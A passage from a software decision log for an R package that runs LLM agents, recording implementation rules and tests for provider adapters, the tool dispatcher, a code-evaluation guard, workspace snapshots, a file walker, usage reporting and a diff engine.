  service (contract 7.0 list and P01's count of 39 unchanged); no section amended. The 2026-10-04
  open point (classifier coverage, IC-74 P12 row) is closed by FIX-6.
- Tests: test-provider-anthropic.R: 3 stream blocks (warns or messages, failing build() and
  `fixtures`, http_json goldens) and 7 classifier blocks (wire replay, built-in classifiers via
  gptr_check(), wire shape/order/signal, a differing golden or fixture, usage goldens, P01's fake
  classifier, s1-emulate notice), plus the plan's missing-fixtures test adapted (item 4); fixtures
  `fixtures/classifier/typesafe-system-one/` (19 cases) and `ollama-system-one/` (13). Evidence:
  progress/P12.md Task 3; progress/fixes.md Task FIX-6.

## D-027 - P12 Chat Completions normaliser: IC-74 usage, resolved compat, typed stops, merged reasoning_details (2026-10-04)
- Rule: `completions_normaliser()` (`R/provider-openai-completions.R`, also Ollama chat, IC-74; 04
  section 8.1):
  1. `completions_usage()` (07 section 5; D-022): a field left out keeps P05's legacy zero; a
     reported null or a value that is not a nonnegative number is NA; the cache read is the first
     known of `prompt_tokens_details.cached_tokens`, `prompt_cache_hit_tokens`, `cached_tokens`
     (only nulls: cache read and input NA); `"usage": null` is no report; a stream without usage
     keeps the core's unknown usage.
  2. Unknown usage in goldens is JSON null: `g_usage_unknown()` (`make_fixtures.R`) for failed or
     truncated fixtures without usage; `adp_golden_message()` projects NA to NULL as
     `usage_to_json()` does.
  3. Compat comes from the resolved provider record:
     `compat_flags(adp_provider_record(model, opts) %||% list(id = <provider id>), model)`;
     `adp_provider_record()` is D-023's shared lookup (D-023 item 1, extended;
     `adp_provider_headers()` calls it); every `build()` does the same (04 section 10.1).
  4. `completions_stop()` maps a `finish_reason` that is not one string to `error`;
     `raw_stop_reason` is text (04 section 4.2; D-022 point 3).
  5. Chunk fields are read with `[[`; a bare-string `error` is its message; object tool arguments
     are serialised back to JSON text; a bare-string Mistral `thinking` item is thinking text.
  6. `completions_details()` collects OpenRouter `reasoning_details` linearly and merges consecutive
     `reasoning.text`/`reasoning.summary` fragments of one type and `index` (no conflicting `id`) as
     Pi does, keeping later non-null fields such as `signature`; `reasoning.encrypted` and other
     items stay verbatim, null items drop; `completions_assistant()` replays the merged array
     (20,000 deltas: one item of 129 KB, not 20,000 items of 2.0 MB).
  7. `completions_error_info()` takes a numeric code as an HTTP status only when it is one whole
     number from 100 to 599 (as `google_error_info()`, D-034 item 3), never coerced, so no warning
     escapes `push()`; the type or code text still classifies it (`server_error`: overload, status
     503).
- Contract-visible: none; no section amended.
- Tests: test-provider-openai-completions.R: 6 blocks (null usage, non-string finish reasons,
  resolved compat record, string error/object arguments/bare thinking, merged reasoning_details,
  non-HTTP error codes). Evidence: progress/P12.md Task 4; item 7: progress/P12.md Plan acceptance.

## D-028 - P06 session verbs: no chat on decision models, checked enqueue, mode changes keep run invariants (2026-10-04)
- Rule: `session_set_model()`, `session_set_mode()`, `mode_block_text()`, `session_enqueue()`
  (`R/session-object.R`):
  1. `session_set_model()` resolves `ref` purely and refuses a `type = "classifier"` model before
     anything is appended or emitted, as `provider_stream()` does (D-017 item 3; IC-74, 07
     sections 1 and 6); `model_canonical()` also returns `type` (NULL for a router or an unresolved
     ref); `session_new()` stays lenient (`provider_stream()` refuses at the first request).
  2. `queue_blocks_check()` (via `block_ok()`, D-138) requires an unnamed list of complete user
     content blocks (`text`, `image`, `context`), and text only for a steer from a user source
     (`pipe`, `pause_menu`, `repl`, `api_user`), even on an idle session; otherwise nothing is
     queued or emitted (04 section 4.2, IC-55; steering rule of progress/P06.md Task 1). Follow-ups,
     extension notes and agent reports keep their user-role shapes; operator relays stay text-only.
  3. Attachments are redacted with the `context` profile at ingress, as the text is (03
     section 6.5).
  4. Only a `mode` context block of rank 3 or more supplies the operator note (IC-52); a session or
     project block named `mode`, or a body whose `attrs$name` names another mode, gives the one-line
     notice instead.
  5. `mode_apply_run()`: a nested run takes the stricter of its outer run's mode and the new one
     (IC-53 item 4); `r` evaluates in a scratch overlay exactly while the effective mode is `plan`
     (IC-15); the note is queued only when the run's mode changes and names the effective mode;
     supersedes P11 ambiguity 14's parenthetical (the overlay follows the effective mode; P11's
     execute menu at `agent_end` is unchanged).
  6. Model code of the same session tree may enqueue only the first input of a never-run session as
     a `follow_up` (no entries, no live run, empty queue; P08 ambiguity 5); steers and later items
     are refused (IC-55).
- Contract-visible: `gptr_error_not_available` (`member` = resolved ref,
  `provided_by = "a conversational model"`) from `session_set_model()`;
  `gptr_error_invalid_argument` with `arg = "blocks"`; `gptr_error_permission` for model-code
  enqueue. No section amended.
- Tests: test-session-object.R: 7 blocks (classifier refused, nested tightening, plan-mode scratch,
  rank-3 mode block, attachment check, ingress redaction, model code IC-55). Evidence:
  progress/P06.md Task 6.

## D-029 - P12 Chat Completions bodies: tools only for tool callers, image notes, tool-result bridge, memo keys (2026-10-04)
- Rule: `completions_build()`, `completions_tool_results()` (`R/provider-openai-completions.R`, also
  Ollama chat, IC-74); compat from `adp_provider_record(model, opts)`, headers via
  `adp_merge_headers(..., auth = c("authorization", "api-key"))` (D-023 items 1 and 3, D-027
  item 3):
  1. A model whose record says `tool_call = FALSE` gets no `tools` (not even `tools: []`) and no
     `tool_choice`; history tool calls and results are still sent (07 section 1, IC-74).
     `model_resolve()` sets `tool_call = isTRUE(...)`, so a user or plugin `gptr_provider()` model
     must declare `tool_call = TRUE` and generic `lmstudio/`, `llamacpp/`, `vllm/` ids get no tools
     (P05 decision); only a raw record without the field keeps the plan's behaviour.
  2. No `tool_choice` without a tools array.
  3. For a model without image input each tool-result image becomes "(image omitted: this model does
     not accept images)" in the `tool` message after the text; no image message follows (D-023
     item 4).
  4. With `requires_assistant_after_tool_result`, the bridging assistant message precedes every user
     message after tool results, including the `returns` instruction and the "Attached image(s) from
     tool result:" message, with no second bridge after it (report 09 sections 3.2-3.3, Pi).
  5. Message and tool-result memo pieces are also keyed by image input, the `reasoning` flag and a
     hash of the compat record (04 section 8.1 memo, plan ambiguity 7).
- Contract-visible: none; no section amended. Open: P07's `request_build()` and the T1 tool catalog
  still advertise tools to a `tool_call = FALSE` model, which this adapter drops without a notice
  (P05/P07 owners).
- Tests: test-provider-openai-completions.R: 6 blocks (resolved compat and headers, no tools without
  tool calling, image-only omission note, bridge order, memo keys, `model_resolve()` reach);
  `gptr_check()` 25 checks, 0 failed. Evidence: progress/P12.md Task 5.

## D-030 - P06 dispatcher never throws on malformed tool, policy, risk or UI output; calls stay paired (2026-10-04)
- Rule: `R/agent-dispatch.R` keeps 04 section 7.6 (`dispatch_tools()` never throws, `perm_check()`
  fails closed) and INFRA-10 (paired events):
  1. `call_risk()`: a risk record without one `level` from 0 to 4 counts as level 3 (IC-54); a
     numeric level is stored as an integer.
  2. `dispatch_one()` wraps `dispatch_steps()`: an unexpected error becomes the error result "Tool
     <name> failed in the dispatcher: <message>" with its tool-result message and
     `tool_execution_end`; an interrupt still unwinds.
  3. `tool_result_check()` (direct and nested): content must be text/image blocks (`block_ok()`,
     D-138), `details` NULL or a named list, `is_error`/`terminate` NULL or one logical; otherwise
     an error result.
  4. A policy answer that fails P02's `ext_policy_ok()` (04 section 10.2 row 12) denies, including a
     `modify` whose `input` is not a named list and a `reason` that is not one string; NULL and a
     list without `decision` stay "no opinion".
  5. `perm_ask()`: a UI answer that is not a list denies with "the user declined" (04 section 10.2
     row 22); feedback that is not one non-empty string is dropped; the request's `reason`,
     `suggested_rule`, `undo_note` are one string or NULL (04 section 7.11) and every `perm_check()`
     reason is one string.
  6. `nested_execute()` emits a nested call's `tool_execution_end` from `on.exit()` before the outer
     call's end; `nested_next_id()` numbers `<outer>/<k>` per outer call in `run$nested_seq` (IC-53
     item 3).
  7. `tool_frozen()` keys the parsed-schema memo on the frozen tool array (IC-68).
  8. Input fields (`INVALID_JSON`, `code`, `path`, `questions`, `question`) are matched with `[[`; a
     nested member listed with a non-numeric level passes the gate (`nested_listed_level()`).
  9. `dispatch_call()`/`tool_interrupted()`: an interrupt anywhere in a call records the error
     result and end event, "Interrupted after <s> s; side effects may have occurred." once
     `execute()` started, else "Interrupted before the tool ran; the call was not executed."; no
     `tryCatch(interrupt =)` (G3); a store error ends the run without a second record; the append
     runs in `suspendInterrupts()`; one-shot control tokens end with the call (03 sections 6.2, 6.3,
     6.8.3; L19).
  10. Content names are dropped; `usage` must be NULL or a list; the tool-result message is encoded
      as the store does before it is appended, else the error result "The result of <name> cannot be
      recorded in the transcript: <message>".
- Contract-visible: the error-result texts of items 2, 9 and 10 and the "the user declined" denial;
  no section amended.
- Tests: test-agent-dispatch.R: 15 blocks (risk records, internal failure, malformed results, nested
  pairing and ids, modify and reason, UI answers, frozen schema, exact fields, interrupts at the
  prompt and in hooks, named images, unrecordable result). Evidence: progress/P06.md Task 7.

## D-031 - P12 Responses normaliser: IC-74 usage, typed status and error codes, items found by id (2026-10-04)
- Rule: `responses_normaliser()` (`R/provider-openai-responses.R`):
  1. `responses_usage()` follows D-027 item 1 (`completions_count()`, `completions_first()`; 07
     section 5); usage that `response.failed` reports is kept on the error's partial message;
     goldens `failed` and `truncated` record unknown usage (`g_usage_unknown()`).
  2. `responses_str()`: a `status`, `incomplete_details.reason` or error `code` that is not one
     string is never used as text; a terminal response without `status` takes it from its event
     (`response.completed`: `stop`), as Pi's `mapStopReason()` (04 sections 2.2, 4.2; D-022 point
     3).
  3. An SSE `event: error` without `type`, and a `data` object with only `error`, are error events;
     a bare-string error is the provider's message (08 section 3.3).
  4. Fields are read with `[[`; items are found by `item_id`, then `output_index`; a non-object item
     is ignored; a message item without id gets no signature; a done item without `phase` keeps the
     added item's; a call without an `fc_` id keeps its call id alone; an empty summary or content
     list does not blank streamed text.
- Contract-visible: none; no section amended.
- Tests: test-provider-openai-responses.R: 8 blocks (null usage, error-code classes, stream error
  shapes, length vs other statuses, `item_id` deltas, non-object items, a call finished from
  `response.completed`, empty done lists). Evidence: progress/P12.md Task 6.

## D-032 - P12 Responses bodies: resolved compat and headers, tools only for tool callers, exact signatures (2026-10-04)
- Rule: `responses_build()`, `responses_assistant()` (`R/provider-openai-responses.R`):
  1. `compat_flags(adp_provider_record(model, opts) %||% list(id = <provider>), model)` and
     `adp_merge_headers(..., auth = "authorization")` (D-023 items 1 and 3, D-027 item 3; 04
     section 10.1): a session-scoped provider keeps its compat (explicit cache mode) and headers, a
     session record shadowing `openai` can switch the explicit mode off (plan ambiguity 13), and no
     header is sent twice.
  2. `tool_call = FALSE` gives no `tools`, `tool_choice` or `additional_tools` item (operator text
     still a developer message; history calls and results sent); no `tool_choice` without tools (07
     section 1, IC-74; D-029 items 1 and 2); catalog `openai` models declare `tool_call = TRUE`, a
     user or plugin `gptr_provider()` model must.
  3. `responses_text_signature()` takes the id and `phase` only when each is one string; otherwise
     the block replays as plain assistant text and a non-string phase is left out.
- Contract-visible: none; no section amended.
- Tests: test-provider-openai-responses.R: 3 blocks (resolved record, no tools without tool calling,
  exact signature fields); `gptr_check()` 31 checks, 0 failed. Evidence: progress/P12.md Task 7.

## D-033 - P06 recovery: unknown or estimated usage proves no overflow, definitive failures not retried (2026-10-04)
- Rule: `is_context_overflow()`, `run_retryable()`, `err_class()`, `retryable_error_text()`,
  `agent_retry_delay()` (`R/agent-run.R`):
  1. Known prompt counts (`input`, `cache_read`) are a lower bound: a left-out field keeps P05's
     zero; NA, an explicit null or a value that is not a nonnegative number adds nothing; an
     overflow is proven only when they exceed the window (`stop`) or reach 99% with a known zero
     output (`length`; an unknown output never counts as zero); `estimated = TRUE` usage proves
     nothing (IC-74, 07 section 5; Pi).
  2. `run_retryable()` is FALSE whenever `is_context_overflow(msg, NULL, err)` holds (Pi
     `_isRetryableError()`).
  3. Records of class `no_key`, `not_available`, `untrusted`, `invalid_argument`, `invalid_spec`,
     `missing_package` are never retried, like `auth` and `spend_cap`; `internal` keeps the text
     rule; `provider_classes()` unchanged (stored as `gptr_error_provider` with `error_type`).
  4. Fields are read with `[[` and shape-checked; malformed messages, usage, counts, windows, error
     records, classes or statuses give FALSE, NA or `"provider"`; `agent_retry_delay(attempt)`
     refuses an attempt that is not a whole number >= 1 with `gptr_error_invalid_argument` (as P04's
     `retry_backoff()`); attempts >= 3 give 4 s.
- Contract-visible: none; no section amended.
- Tests: test-agent-run.R: 7 blocks (unknown and estimated usage, malformed records, overflow and
  definitive failures never retried, `agent_retry_delay()`). Evidence: progress/P06.md Task 8.

## D-034 - P12 Gemini normaliser: IC-74 usage, typed finish reasons and errors, malformed parts harmless (2026-10-04)
- Rule: `google_normaliser()`, `google_error_info()` (`R/provider-google.R`):
  1. `google_usage()` follows D-027 item 1 (`completions_count()`, `completions_first()`; 07
     section 5); `"usageMetadata": null` is no report; each report replaces the last (Pi); goldens
     `unknown_finish` and `truncated` record unknown usage.
  2. A `finishReason` that is not one string is an `error` stop; `raw_stop_reason` is text
     (`adp_chr()`); the message names it (`unknown` without text) and appends `finishMessage` only
     when it is one string (04 section 4.2; D-022 point 3).
  3. A bare-string `error` is a provider error with that text; `code` is a status only when it is
     one whole number from 100 to 599 (never coerced, so nothing escapes `push()`, 04 section 8.1);
     `status` only when it is one string (09 section 2.1; D-031 item 3).
  4. Fields are read with `[[`; non-object parts, `functionCall`, candidates or `content` are
     ignored; a text part counts only when `text` is one string; a thought signature is kept only
     when it is one string; a nameless call gets a generated id with prefix `call` (block name
     `unknown_tool`); a response id without alphanumerics gives the fragment `x`; a generated
     `<name>_<fragment>_<n>` takes the next `n` free in its message.
- Contract-visible: none; no section amended.
- Tests: test-provider-google.R: 5 blocks (null usage, non-string finish reasons and signatures,
  error chunk shapes and codes, non-object parts and nameless calls, repeated call ids). Evidence:
  progress/P12.md Task 8.

## D-035 - P12 Gemini bodies: resolved headers, tools only for tool-calling models, image notes in tool output (2026-10-04)
- Rule: `google_build()`, `google_tool_results()` (`R/provider-google.R`, `builtin:google`):
  1. `adp_merge_headers(headers, adp_provider_headers(model, opts), auth = "x-goog-api-key")`: a
     session-scoped provider keeps its headers (04 sections 10.1, 10.2 row 1); the adapter's headers
     and key win, and a record's key header is sent only when the adapter sends none (D-023 items 1
     and 3).
  2. `tool_call = FALSE` gives no `tools` and no `toolConfig`; history
     `functionCall`/`functionResponse` parts are still sent (07 section 1, IC-74; D-029 item 1,
     D-032 item 2); catalog `gemini-3.8-flash` declares `tool_call = TRUE`, a user or plugin
     `gptr_provider()` model must.
  3. Without image input each tool-result image becomes "(image omitted: this model does not accept
     images)" in `functionResponse.response` after the text, once per image, with no image content;
     with image input unchanged (`functionResponse.parts` on Gemini 3, a following "Tool result
     image:" content on 2.5) (D-023 item 4, D-029 item 3). Amended by D-395:
     `functionResponse.parts` on a model with thinking levels, not by version.
- Contract-visible: none; no section amended.
- Tests: test-provider-google.R: 3 blocks (resolved headers, no tools without tool calling, omission
  note in the tool output); `gptr_check()` 30 checks, 0 failed. Evidence: progress/P12.md Task 9.

## D-036 - P06 request shaping: router fallbacks, per-branch switches, colon ids, IC-74 context estimates (2026-10-04)
- Rule: Task 9 request shaping (`R/agent-run.R`), used by Task 10's engine and `ctx$set_model()`:
  1. An unusable router answer (unresolvable model, no model string, decision-only model) falls
     back to `model_default("chat")` with a `router_fallback` diagnostic, keeping the branch's last
     `gptr.router` state; a decision-only default is refused (`gptr_error_not_available`) before any
     append; a non-JSON router state is dropped with a `router_state` diagnostic (IC-69, IC-74).
  2. Switches are counted per branch (baseline: last `model_change`, `path_model_ref()`):
     `model_change`, `gptr.router` and `route` only when the model changes, fallbacks included
     (IC-69 over the literal "a `route` event" of 04 section 10.2 row 4).
  3. `run_target()` refuses a decision-only session model (`stream_chat_model()`,
     `gptr_error_not_available`) before any request is built (IC-74; D-017, D-028).
  4. Model ids may hold a colon (`loc/qwen3:8b`): the whole id is tried first; a suffix is thinking
     only if in `catalog_thinking_levels`, else `gptr_error_unknown_model` (IC-74).
  5. Router, pending `ctx$set_model()` and session thinking levels pass `model_clamp_thinking()`.
  6. The fallback freeze evaluates `parameters()` and `available()` with the session ctx (04
     section 9.1); `available()` not `TRUE` leaves the tool out; a throw or a non-object schema
     leaves it out with a `tool_left_out` diagnostic.
  7. Every copy of an elided image id is elided at once (IC-67: one stated cache break).
  8. Context estimates (IC-74; 07 section 5; 03 section 12.5): only a finite provider-reported
     total anchors; after a compaction its message, the kept tail and the frozen prompt count;
     P07's `prompt_request_estimate()` counts the messages sent (`entry_messages()`; images at
     block size else 768x512; an elided image as its omitted text, `request_fallback()` eliding
     before it estimates); an unknown count keeps the multiplier, an omitted one is P05's legacy
     zero.
- Also: `plugin_state_persist()` writes a state emptied to `{}`; `run_returns()` reports an
  unappliable `returns` schema as the same notice instead of throwing.
- Contract-visible: none amended; diagnostics `router_fallback`, `router_state`, `tool_left_out`.
- Tests: test-agent-run.R: 13 blocks (44 expectations). Evidence: progress/P06.md Task 9.

## D-037 - P09 static guard: namespaced calls, function arguments, stdin readers, every secret marker; never throws (2026-10-04)
- Rule: `eval_guard()`, `eval_assign_targets()`, `gptr_shim()` (`R/eval-guard.R`; called without a
  handler by Task 8's `eval_run()`; the guard also serves P18's `r`):
  1. `pkg::fun(...)` heads drive the indirect-name and stdin checks like bare heads (IC-67; 04
     section 7.9); `pkg::name` stays refused; `base::quote(q())` is not flagged.
  2. No parseable input makes the guard, targets or shim throw (04 sections 2.2, 7.9): an empty
     `scan()` file is stdin; empty targets define nothing; no `NA` or `""` name; `gptr_shim()`
     rewrites top-level calls only; a `function` head defines only with pairlist formals and a body.
  3. Every literal secret marker is refused with the redactor's grammar (`R/auth-redact.R`); an
     incomplete `[secret:` is refused as `"[secret:"` with a `Sys.getenv()` hint (03 section 6.5);
     strings that are not valid UTF-8 are matched bytewise.
  4. Stdin readers are found by `match.call()` against base/utils, never evaluating; reader defaults
     count (`readLines()`, `parse()`); `readBin`, `readChar`, `read.csv2`, `read.delim(2)` added; a
     call passing `...` or refused by R is not flagged; `readline` is not a reader (still blocked).
  5. `q`/`quit` as the function argument of `do.call`, `match.fun`, apply, `Map`, `Reduce`,
     `Filter`, `Find`, `Position` is exempt only if the code defines that function (IC-67);
     `base::"q"` counts as a name.
- Known limit: about 2,000 nested terms overflow R's node stack in the walk, before evaluation
  (fails closed).
- Contract-visible: none.
- Tests: test-eval-guard.R: 7 blocks (74 expectations); a 70,000-input fuzz gave 0 errors and 0
  warnings. Evidence: progress/P09.md Task 1.

## D-038 - P06 run engine: partial usage kept, scoped nested pumps, redactor failure, settlement on store failure (2026-10-04)
- Rule: Task 10 run engine (`R/agent-run.R`), used by P07, P08, P13, P14, P19 and P21:
  1. The estimator fills usage only when the record is missing, refused by `usage_as()` or has no
     known positive input, output or cache count (`run_usage_reported()`); a partial report
     keeps its `NA`s in message, row and totals (07 section 5; 04 section 4.3; D-021, D-025,
     D-024 item 2).
  2. `gptr_error_context_overflow`'s `tokens` is the provider-reported input, else `NA`.
  3. The outermost pump (`reactor_depth() == 0`) runs every run's FIFO tools, a nested pump only
     the awaited runs' (IC-57).
  4. A stream redactor that failed closed drops its held text with a registry diagnostic; the
     response is recorded as usual (D-010).
  5. Settlement completes when the store fails (`run_settle_persist()`; 04 section 7.6, R2): an
     `idle` run settles `error` with the store's condition (non-gptr: `gptr_error_internal`), a run
     with its own outcome keeps it plus a diagnostic (event `settle`); `run_abort()`'s append
     likewise (event `abort`), so the interrupt, not a store error, is re-signalled.
  6. An abort before the stream's `start` records an empty message of `run$model` with request id
     and route (`run_partial_message()`).
- Unchanged: the estimator fill itself (D-024 item 2, D-025 item 2, D-033 item 1, D-036 item 8 rely
  on it) and `provider_stream()`'s IC-74 refusals through `run_fail()`.
- Contract-visible: none amended.
- Tests: test-agent-run.R: 10 blocks (77 expectations). Evidence: progress/P06.md Task 10.

## D-039 - P10 r-call marker: ns_r_call() never forces or calls a gptr_r_call binding (2026-10-04)
- Rule: `ns_r_call()` (`R/tool-namespace.R`) reads a `gptr_r_call` binding only when it is neither
  lazy nor active (`rlang::env_binding_are_lazy()`, `env_binding_are_active()`; architecture
  section 9.1), so the frame walk never forces a promise or calls an active binding (architecture
  section 6.4 R3); the `r` tool binds the marker as a plain local value.
- Contract-visible: none; `ns_r_call()` still returns the innermost marker or `NULL`.
- Tests: test-tool-namespace.R: "a lazy or active binding called gptr_r_call is neither forced nor
  called" (3). Evidence: progress/P10.md Task 1.

## D-040 - P09 workspace snapshot: missing arguments listed, display text valid UTF-8, linear on big workspaces (2026-10-04)
- Rule: `R/env-snapshot.R`:
  1. A binding holding R's missing argument is a row (kind `value`, class `<missing>`, shape `""`,
     no address, fingerprint or size), found by `env_snap_missing()` (`.subset2()`) before any
     `get()`, so nothing throws or is copied (04 sections 2.2, 7.9); `<workspace>` shows
     `x  <missing>` and a later assignment is `modified`.
  2. Names, classes, shapes and `user ran:` text pass `env_text()` (`as_utf8()`, then `<xx>`
     escapes); snapshot `name`s keep the exact binding names (IC-62).
  3. `env_fmt_n()` passes `decimal.mark = "."`, so counts ignore `OutDec`.
  4. Same output, no quadratic loops: the data frame is built once and `previous` matched once;
     `changes_lines()` cuts to `budget + 1` lines before trimming.
- Contract-visible: none; columns, kinds and line grammar unchanged.
- Tests: test-env-snapshot.R: 4 blocks (21 expectations); test-copy-eval.R: 1 row. Evidence:
  progress/P09.md Task 2.

## D-041 - P10 walker: prune list wins at the walk root, git wildmatch brackets, one ignore order, odd names (2026-10-04)
- Rule: `R/tool-walk.R` (`walk_files()`, `glob_to_regex()`, the ignore engine; for P11, P16, P18):
  1. Prune rules are evaluated alone and drop entries before ignore rules, so no negation
     re-includes a pruned directory; `prune = character()` turns pruning off (04 section 7.10).
  2. (superseded by item 8)
  3. Walked directories read `.gitignore`, `.ignore`, `.gptrignore` in the ancestors' order.
  4. Non-ASCII paths work in a non-UTF-8 locale, where base `basename()`/`dirname()` stop (IC-62;
     architecture section 6.6): basename by `sub()`, root helpers on `fs_path()` bytes,
     `git_root_of()` returns `as_utf8()`, `resolve_tool_path()` passes `fs_path(p)` to
     `path.expand()`.
  5. Prune rules match paths relative to the walk root; ignore rules stay relative to the git root.
  6. A git root at `/` or `C:/` is joined without trailing slashes, keeping ancestor rules.
  7. Entry names that are not valid UTF-8 are skipped, not descended, and counted in the
     `invalid_names` attribute, for P11's `find`/`ls` (`walk_list_dir()` lists).
  8. Bracket expressions follow git's wildmatch and always compile (`glob_class()`); in ignore
     files an unclosed bracket or unknown class drops the rule, a reversed range keeps its first
     character and a class never matches `/` (case folding: superseded by D-147); in globs a
     reversed range or unknown class is `gptr_error_invalid_argument` and an unclosed `[` stays
     literal; escaped braces are literal; `spec_regex_ok()` drops or refuses an uncompilable PCRE.
     Known difference: the walker matches characters, git bytes.
  9. Names holding a newline match like git: `glob_anchor()` emits `(?s)^...\z`.
- Contract-visible: `walk_tree()`/`walk_files()` gain attribute `invalid_names`; `glob_to_regex()`
  can raise `gptr_error_invalid_argument` and returns a `(?s)` PCRE (`perl = TRUE`); internal
  `glob_translate()` takes `git`, not `braces` (04 section 7.10 not amended).
- Tests: test-tool-walk.R: 10 blocks (30 expectations). Evidence: progress/P10.md Task 2.

## D-042 - P06 gptr_usage(): unknown usage prints as unknown, unknown model is the NA group, S1 log not swallowed (2026-10-04)
- Rule: `gptr_usage()` (07 section 5: missing usage remains unknown):
  1. The footer prints `unknown cost` (`format_cost()`, never `$NA`; zero is `$0.0000`), `unknown
     tokens in` (`format_count()`; input plus cache reads) and `1 request`; group sums and `totals`
     keep `sum()` without `na.rm` (D-024).
  2. `by = "model"` groups an unknown provider or model as `NA`, never a pasted `"NA/NA"`.
  3. `x = NULL` reads P05's `usage_log()` without a catch-all; a failure surfaces.
- Not a deviation: `detail = TRUE` binds the given sessions' own ledgers; children roll up only for
  `detail = FALSE` (04 section 6.5).
- Contract-visible: none amended.
- Tests: test-session-budget.R: 6 blocks (47 expectations). Evidence: progress/P06.md Task 11.

## D-043 - P09 describers: odd columns, invalid UTF-8, missing args, RC objects, S4 slots, budgets, line results (2026-10-04)
- Rule: `R/env-describe.R`; the plan's 20 fixture descriptions are unchanged byte for byte:
  1. Data frame columns that are not plain vectors show class and shape (`$ m <matrix> 3 x 2`) and
     `<list>`-style cells (`dsc_leaf_col()`).
  2. Every level passes `env_text()` before it is measured, names in `describe_binding()` too:
     valid UTF-8 with `<xx>` escapes (IC-62).
  3. A missing argument is read with `.subset2()`; `describe_binding()` returns `name: <missing>`
     (`env_snap_missing()` before any `get()`, no copy left; D-040 item 1).
  4. Reference class objects are read through `as.environment()` (`dsc_leaf_env()`).
  5. A `NULL` S4 slot shows `<NULL> length 0`; slot names come from attribute names (IC-71).
  6. Silent and within budget: lm `summary()` under `suppressWarnings()`; strings cut to 40
     characters; `dsc_fit()` cuts an overlong first line and the `<?>` note.
  7. A forced `level` must be a whole number >= 1, else `gptr_error_invalid_argument` (04 section
     2.2); a level above the method's last gives its richest.
  8. A method result must be lines (`dsc_lines()`: non-empty atomic, no `NA`); otherwise
     `describe_value()` returns the default description, checked not signalled (04 section 6.6);
     a forced-level retry that is not lines is skipped.
- Known limits (R semantics): S3 dispatch may load an installed S4 class's namespace; a method
  that throws costs one copy of the object (04 section 7.9 R4 exception; copy row `allow = 1L`).
- Contract-visible: none in 04 section 6.6.
- Tests: test-env-describe.R: 11 blocks (54 expectations); test-copy-eval.R: 2 rows. Evidence:
  progress/P09.md Task 3.

## D-044 - P06 gptr_fork(): closing entries, classed id refusals, cancel reason, IC-53 risk, cut values, own freeze (2026-10-04)
- Rule: `gptr_fork()` (`R/session-object.R`, `R/session-store.R`):
  1. A boundary extends over the message-less entries right after it (value, model or mode change,
     compaction, label), so a cut keeps its turn's `gptr.value`; `custom_message` never extends.
  2. An empty or over-10000-byte entry id is refused with `gptr_error_invalid_argument`
     (`arg = "at"`, 04 section 1.1) before `session_before_fork`.
  3. A cancel reason is used only when it is one non-empty string, else "no reason given";
     decisions are read with `[[` (D-030 item 8).
  4. `session_control_check()`'s IC-53 refusal carries `risk = 4L` (IC-53 item 3).
  5. A cut inside a turn keeps only the values recorded before it (`fork_values()` drops each
     record whose `gptr.value` entry the cut leaves out; records without an entry keep the turn
     rule).
  6. `fork_frozen()` shares the source's prompt only when the copied path holds its `gptr.frozen`
     entry; otherwise the fork freezes at its first run and its file starts with its own
     `gptr.frozen` (04 sections 11.4, 5.1; 03 section 10.2 item 5).
  7. `gptr.forkOf.entry` is the last entry the fork copied (`fd$leaf` after `store_fork()`), never
     a dropped label (P16's `ckpt_rewind_ops()`); S22 unchanged.
- Also: the source's rank-0 specs are registered after `session_new()`, so the fork's finalizer
  drops them.
- Contract-visible: none amended.
- Tests: test-session-object.R, test-session-store.R: 12 blocks (89 expectations). Evidence:
  progress/P06.md Task 12.

## D-045 - P09 user-expression log: the task callback never throws on parser output (2026-10-04)
- Rule: R drops a task callback that signals an error, so `gptr_history` must not throw on any
  parsed expression; `user_log_scan()` replaces the plan's `user_log_is_gptr()`, and
  `user_log_state$active` is gone.
  1. `user_log_scan()` walks the call tree breadth-first and linearly with `as.list()`, joining each
     level with `unlist(recursive = FALSE, use.names = FALSE)` (never recursive, never
     `do.call(c, ...)`).
  2. An expression nested more than 5,000 calls deep (R's default `expressions`) is logged as
     `<expression nested more than 5000 calls deep>` and never deparsed; levels include the defaults
     of `function()` formals (a pairlist child's elements join its level; an empty symbol ends
     there).
  3. A multi-line deparse (at most 120 lines) is trimmed and joined into one line (04 section 7.9):
     `"; "` between statements, a space when the untrimmed line ends with `{` or a space or the next
     starts with `}` or `else`; the one-line text parses to the same expression.
  4. The text passes Task 2's `env_text()` before the 120-character cut, so it is valid UTF-8 and
     cut by characters (IC-62; conventions section 4).
  5. `user_log_start()` registers when `getTaskCallbackNames()` lacks `gptr_history`;
     `user_log_stop()` removes every callback of that name.
  6. `gptr:::gptr(...)` and `"gptr"::"gptr"(...)` are filtered like `gptr::gptr(...)`; other package
     functions (`gptr::gptr_last()`) are logged.
  7. `user_log_start()` refuses a session id that is not one string (NULL, NA) with
     `gptr_error_invalid_argument` before changing anything (04 section 2.2).
  8. A `deparse()` error (non-UTF-8 backtick names in a UTF-8 locale; an `f(1)(1)...` chain past the
     C stack check) is logged as `<expression that cannot be deparsed>`: `user_log_text()` runs
     `user_log_line()` in `tryCatch()` with only `expr` in its frame (R3).
- Contract-visible: none (internal signatures, callback name, the 20-entry and 120-character limits
  and `user_expr_log()` unchanged).
- Tests: test-env-history.R: 10 added blocks; test-copy-eval.R: the history task callback copy
  row (0 copies). Evidence: progress/P09.md Task 4.

## D-046 - P10 diff engine: collision-free no-newline keys, checked arguments, O(D^2) Myers, O(n log n) LIS (2026-10-04)
- Rule: the plan-literal `R/tool-diff.R` defects are fixed as below; whole-file diffs of `edit`,
  P15's document writer and P16's checkpoints depend on them.
  1. Lines are compared as integer codes; a last line without its newline gets the negated code, so
     no line text can collide with it.
  2. `diff_unified()` raises `gptr_error_invalid_argument` for a bad `path`, `old`, `new` or
     `context`.
  3. `context` is clamped to the edit script's length (no integer overflow).
  4. Myers `v` spans diagonals -(D + 1) .. D + 1 and each round keeps only its window -d .. d
     (O(D^2) memory); the backtrack loops over `rev(seq_len(d))`.
  5. `diff_hunks()` renders the rows of all hunks vectorised (linear in hunks); `diff_match()` keeps
     its stack in four integer vectors with a top index.
  6. `diff_lis()` keeps the tails in length-n vectors with a counter (append in O(1), else binary
     search; O(n log n)), replacing the plan's `findInterval()`, which scans `vec` on every call
     (`checkSorted` needs R >= 4.5.0); same result.
- A diff whose budget is smaller than its truncation notice is the notice alone (documented).
- Contract-visible: none (signatures, classes and output format unchanged; identical outputs
  wherever the plan-literal source worked).
- Tests: test-tool-diff.R: 9 added blocks (incl. git apply property test, LIS reference, moved-block
  timing). Evidence: progress/P10.md Task 3.

